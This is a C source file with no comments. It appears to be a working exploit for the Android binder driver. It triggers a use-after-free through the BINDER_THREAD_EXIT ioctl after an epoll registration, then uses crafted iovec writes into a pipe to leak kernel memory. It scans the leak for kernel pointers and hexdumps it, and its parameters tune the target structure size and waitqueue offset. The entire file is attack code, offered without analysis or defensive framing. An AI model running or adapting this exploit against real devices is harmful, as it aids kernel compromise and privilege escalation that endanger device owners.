#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <sys/uio.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/types.h>
#include <poll.h>

#define BINDER_THREAD_EXIT 0x40046208ul
#define IOVEC_SIZE 8

static int count_kptrs(const unsigned char *buf, size_t len)
{
    int n = 0;
    for (size_t i = 0; i + 4 <= len; i += 4) {
        unsigned int v;
        memcpy(&v, buf + i, 4);
        if (v >= 0xc0000000u && v < 0xe0000000u)
            n++;
    }
    return n;
}

static int try_leak(unsigned bt_sz, unsigned wq_off, unsigned char *out,
                    size_t out_len, int iters)
{
    static char *dummy = NULL;
    if (!dummy) {
        dummy = mmap(NULL, 0x2000, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (dummy == MAP_FAILED) dummy = NULL;
    }
    if (!dummy) return -1;
    memset(dummy, 0, 0x2000);

    unsigned iov_count = bt_sz / IOVEC_SIZE;
    unsigned wq_idx = wq_off / IOVEC_SIZE;

    for (int it = 0; it < iters; it++) {
        int bfd = open("/dev/binder", O_RDONLY);
        if (bfd < 0) return -1;
        int efd = epoll_create(8);
        if (efd < 0) { close(bfd); continue; }
        struct epoll_event ev = { .events = EPOLLIN };
        if (epoll_ctl(efd, EPOLL_CTL_ADD, bfd, &ev) != 0) {
            close(efd); close(bfd); continue;
        }

        struct iovec iov[256];
        memset(iov, 0, sizeof(iov));
        iov[wq_idx].iov_base = dummy;
        iov[wq_idx].iov_len = 0x1000;
        iov[wq_idx + 1].iov_base = (void *)0xDEADBEEF;
        iov[wq_idx + 1].iov_len = 0x1000;

        int pfd[2];
        if (pipe(pfd) != 0) { close(efd); close(bfd); continue; }
        (void)fcntl(pfd[0], F_SETPIPE_SZ, 0x1000);

        pid_t pid = fork();
        if (pid == 0) {
            prctl(PR_SET_PDEATHSIG, SIGKILL);
            usleep(50000);
            epoll_ctl(efd, EPOLL_CTL_DEL, bfd, &ev);
            char tmp[0x2000];
            (void)!read(pfd[0], tmp, 0x1000);
            close(pfd[1]);
            _exit(0);
        }
        if (pid < 0) { close(efd); close(bfd); continue; }

        ioctl(bfd, BINDER_THREAD_EXIT, NULL);
        ssize_t b = writev(pfd[1], iov, (int)iov_count);
        (void)b;
        memset(out, 0, out_len);
        struct pollfd pf = { .fd = pfd[0], .events = POLLIN };
        ssize_t r = -1;
        if (poll(&pf, 1, 600) > 0)
            r = read(pfd[0], out, out_len);
        kill(pid, SIGKILL);
        waitpid(pid, NULL, 0);
        close(pfd[0]);
        close(pfd[1]);
        close(efd);
        close(bfd);
        if (r > 0) {
            int k = count_kptrs(out, (size_t)r);
            if (k >= 3) {
                printf("[+] ITER %d HIT bt_sz=0x%03x wq_off=0x%03x read=%d kptrs=%d\n",
                       it, bt_sz, wq_off, (int)r, k);
                return (int)r;
            }
        }
        if (it % 50 == 49) { printf("."); fflush(stdout); }
    }
    return 0;
}

int main(int argc, char **argv)
{
    setbuf(stdout, NULL);
    signal(SIGPIPE, SIG_IGN);
    unsigned bt_sz = 0xc0;
    unsigned wq_off = 0x30;
    if (argc >= 2) bt_sz = (unsigned)strtoul(argv[1], NULL, 0);
    if (argc >= 3) wq_off = (unsigned)strtoul(argv[2], NULL, 0);
    int iters = 300;
    if (argc >= 4) iters = atoi(argv[3]);

    printf("[+] focused leak bt_sz=0x%03x wq_off=0x%03x iters=%d\n",
           bt_sz, wq_off, iters);
    unsigned char *leak = malloc(0x1000);
    if (!leak) return 1;
    int r = try_leak(bt_sz, wq_off, leak, 0x1000, iters);
    if (r > 0) {
        printf("[+] LEAKED %d bytes, hexdump:\n", r);
        for (int i = 0; i < r && i < 0x400; i += 16) {
            printf("%04x: ", i);
            for (int j = 0; j < 16 && i + j < r; j++)
                printf("%02x ", leak[i + j]);
            printf("\n");
        }
        return 0;
    }
    printf("[-] no leak\n");
    return 0;
}
